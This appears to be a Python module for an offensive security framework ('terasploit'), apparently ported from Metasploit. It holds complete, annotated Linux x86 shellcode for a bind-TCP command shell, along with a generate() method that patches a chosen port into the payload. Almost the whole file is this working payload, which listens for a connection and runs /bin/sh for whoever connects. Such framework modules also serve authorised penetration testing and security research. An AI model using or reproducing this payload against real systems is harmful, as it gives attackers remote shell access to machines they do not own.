import struct
from collections.abc import Mapping, Sequence

from libs.arch import ARCH_X86
from libs.platform import PLATFORM_LINUX
from terasploit.module.payload import (
    SINGLE,
    Payload,
    PayloadHandler,
)


class TerasploitModule(Payload):
    """Linux x86 Command Shell, Bind TCP Inline."""

    NAME: str = "Linux x86 Command Shell, Bind TCP Inline."
    DESCRIPTION: str = "Listen for a connection and spawn a command shell (Linux x86)"
    AUTHOR: Sequence = ["Ramon de C Valle", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.1"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        "modules/payloads/singles/linux/x86/shell_bind_tcp.rb",
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER: object = PayloadHandler.BindTCP
    CACHED_SIZE: int = 78
    ARCH: Sequence = [ARCH_X86]
    PLATFORM: Sequence = [PLATFORM_LINUX]
    PAYLOAD: Mapping = {
        "Offsets": {"LPORT": [21, ">H"]},
        "Payload": bytearray(
            b"\x31\xdb"  #   xorl    %ebx,%ebx
            + b"\xf7\xe3"  #   mull    %ebx
            + b"\x53"  #   pushl   %ebx
            + b"\x43"  #   incl    %ebx
            + b"\x53"  #   pushl   %ebx
            + b"\x6a\x02"  #   pushl   $0x02
            + b"\x89\xe1"  #   movl    %esp,%ecx
            + b"\xb0\x66"  #   movb    $0x66,%al
            + b"\xcd\x80"  #   int     $0x80
            + b"\x5b"  #   popl    %ebx
            + b"\x5e"  #   popl    %esi
            + b"\x52"  #   pushl   %edx
            + b"\x68\x02\x00\x04\xd2"  #   pushl   $0xd2040200
            + b"\x6a\x10"  #   pushl   $0x10
            + b"\x51"  #   pushl   %ecx
            + b"\x50"  #   pushl   %eax
            + b"\x89\xe1"  #   movl    %esp,%ecx
            + b"\x6a\x66"  #   pushl   $0x66
            + b"\x58"  #   popl    %eax
            + b"\xcd\x80"  #   int     $0x80
            + b"\x89\x41\x04"  #   movl    %eax,0x04(%ecx)
            + b"\xb3\x04"  #   movb    $0x04,%bl
            + b"\xb0\x66"  #   movb    $0x66,%al
            + b"\xcd\x80"  #   int     $0x80
            + b"\x43"  #   incl    %ebx
            + b"\xb0\x66"  #   movb    $0x66,%al
            + b"\xcd\x80"  #   int     $0x80
            + b"\x93"  #   xchgl   %eax,%ebx
            + b"\x59"  #   popl    %ecx
            + b"\x6a\x3f"  #   pushl   $0x3f
            + b"\x58"  #   popl    %eax
            + b"\xcd\x80"  #   int     $0x80
            + b"\x49"  #   decl    %ecx
            + b"\x79\xf8"  #   jns     <bndsockcode+50>
            + b"\x68\x2f\x2f\x73\x68"  #   pushl   $0x68732f2f
            + b"\x68\x2f\x62\x69\x6e"  #   pushl   $0x6e69622f
            + b"\x89\xe3"  #   movl    %esp,%ebx
            + b"\x50"  #   pushl   %eax
            + b"\x53"  #   pushl   %ebx
            + b"\x89\xe1"  #   movl    %esp,%ecx
            + b"\xb0\x0b"  #   movb    $0x0b,%al
            + b"\xcd\x80"  #   int     $0x80
        ),
    }
    OPTIONS: Sequence[str] = ["RHOST", "LPORT"]

    def generate(self, ctx) -> bytes:
        """Generate the payload."""
        payload = bytearray(self.PAYLOAD["Payload"])

        offset, fmt = self.PAYLOAD["Offsets"]["LPORT"]
        packed_port = struct.pack(fmt, int(ctx.get_option("LPORT")))

        payload[offset : offset + len(packed_port)] = packed_port

        return bytes(payload)
